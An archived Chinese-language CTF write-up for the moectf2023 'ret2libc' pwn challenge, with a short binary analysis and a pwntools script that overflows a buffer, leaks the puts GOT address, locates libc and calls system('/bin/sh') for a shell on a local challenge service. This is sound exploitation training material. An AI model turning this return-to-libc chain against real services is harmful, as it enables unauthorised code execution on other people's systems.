---
title: moectf2023 - ret2libc
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/24/ret2libc
published_at: '2023-09-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:0e2560b2627d89708e7e065de1f948199a171f92d3240dd77e5ffad7cbad11e4
---

> **原文标题**：moectf2023 - ret2libc
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/24/ret2libc>
> **发布日期**：2023-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`pwn`, NX on, PIE off, Canary off, RELRO partial
ghidra分析为64位程序

## 解题思路

vuln函数里就写了利用ret2libc...和之前一样

## EXPLOIT

```iseeu
import LibcSearcher
from pwn import *
sh = remote('localhost', 39671)
elf = ELF('ret2libc')

putsPlt = elf.plt['puts']
putsGot = elf.got['puts']
popRdiAddr = 0x40117e
vulnAddr = elf.symbols['vuln']

# payload 1
sh.sendline(b'0'*0x58 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(vulnAddr))

sh.recvuntil(b'??\n\n') # skip
data = sh.recv()
putsGotAddr = u64(data[:6] + b'\0\0')
libc = LibcSearcher.LibcSearcher('puts', putsGotAddr & 0xfff)
libcBase = putsGotAddr - libc.dump('puts')
shstrAddr = libcBase + libc.dump('str_bin_sh')
systemAddr = libcBase + libc.dump('system')
retAddr = 0x40122a

# payload 2
sh.sendline(b'0'*0x58 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

Done.
